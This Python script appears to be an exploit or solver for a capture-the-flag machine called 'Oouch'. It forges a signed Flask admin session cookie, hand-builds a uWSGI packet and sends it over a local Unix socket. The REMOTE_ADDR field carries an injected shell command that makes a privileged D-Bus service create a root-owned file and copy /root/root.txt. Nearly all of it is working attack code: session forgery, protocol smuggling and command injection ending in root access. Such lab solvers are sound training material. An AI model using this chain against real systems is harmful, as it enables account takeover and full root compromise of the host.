#!/usr/local/bin/python
import os
import socket
import struct
import sys
from urllib.parse import urlencode

sys.path.insert(0, "/opt/oouch/consumer")

from app import app
from flask import session
from flask.sessions import SecureCookieSessionInterface
from flask_wtf.csrf import generate_csrf


def pack_uwsgi(values):
    encoded = []
    for key, value in values.items():
        key_bytes = key.encode("utf-8")
        value_bytes = value.encode("utf-8")
        encoded.append(
            struct.pack("<H", len(key_bytes)) + key_bytes
            + struct.pack("<H", len(value_bytes)) + value_bytes
        )
    payload = b"".join(encoded)
    return struct.pack("<BHB", 0, len(payload), 0) + payload


def forged_admin_cookie():
    with app.test_request_context("/contact", method="POST"):
        csrf_token = generate_csrf()
        # qtc is seeded first in the consumer database and therefore has ID 1.
        session["_user_id"] = "1"
        session["_fresh"] = True
        serializer = SecureCookieSessionInterface().get_signing_serializer(app)
        return csrf_token, serializer.dumps(dict(session))


def main():
    csrf_token, cookie = forged_admin_cookie()
    body = urlencode({"csrf_token": csrf_token, "textfield": "<script>blocked</script>"})
    injected_address = "198.51.100.10; touch /var/lib/oouch/root-proof; cat /root/root.txt > /tmp/oouch-root-flag; chmod 0644 /tmp/oouch-root-flag; #"
    values = {
        "SERVER_PROTOCOL": "HTTP/1.1",
        "PATH_INFO": "/contact",
        "REQUEST_METHOD": "POST",
        "REQUEST_URI": "/contact",
        "DOCUMENT_BODY": body,
        "HTTP_HOST": "consumer.oouch.trytopwn.test:5000",
        "CONTENT_LENGTH": str(len(body.encode("utf-8"))),
        "CONTENT_TYPE": "application/x-www-form-urlencoded",
        "HTTP_COOKIE": "session=" + cookie,
        "SERVER_NAME": "consumer.oouch.trytopwn.test",
        "SERVER_PORT": "5000",
        "REMOTE_ADDR": injected_address,
    }

    with socket.socket(socket.AF_UNIX, socket.SOCK_STREAM) as client:
        client.settimeout(15)
        client.connect("/tmp/uwsgi.socket")
        client.sendall(pack_uwsgi(values) + body.encode("utf-8"))
        response = []
        while True:
            try:
                chunk = client.recv(4096)
            except socket.timeout:
                break
            if not chunk:
                break
            response.append(chunk)

    raw = b"".join(response)
    if b"200 OK" not in raw or b"Hacking Attempt Detected" not in raw:
        raise SystemExit("uWSGI request did not reach the suspicious-input contact handler")
    marker = "/var/lib/oouch/root-proof"
    if not os.path.isfile(marker):
        raise SystemExit("The privileged D-Bus service did not create its proof marker")
    if os.stat(marker).st_uid != 0:
        raise SystemExit("The proof marker is not owned by target UID 0")

    root_flag_copy = "/tmp/oouch-root-flag"
    if not os.path.isfile(root_flag_copy):
        raise SystemExit("The privileged command did not copy the protected Root Flag")
    if os.stat(root_flag_copy).st_uid != 0:
        raise SystemExit("The copied Root Flag is not owned by target UID 0")
    with open(root_flag_copy, "r") as handle:
        root_flag = handle.read().strip()
    if not __import__("re").fullmatch(r"TTP\{[0-9a-f]{16}\}", root_flag):
        raise SystemExit("The privileged command did not retrieve a valid Root Flag")
    print("PASS: qtc-app -> uWSGI socket -> www-data contact handler -> private D-Bus -> target UID 0")
    print("PASS: the same player-controlled path retrieved the protected Root Flag")


if __name__ == "__main__":
    main()
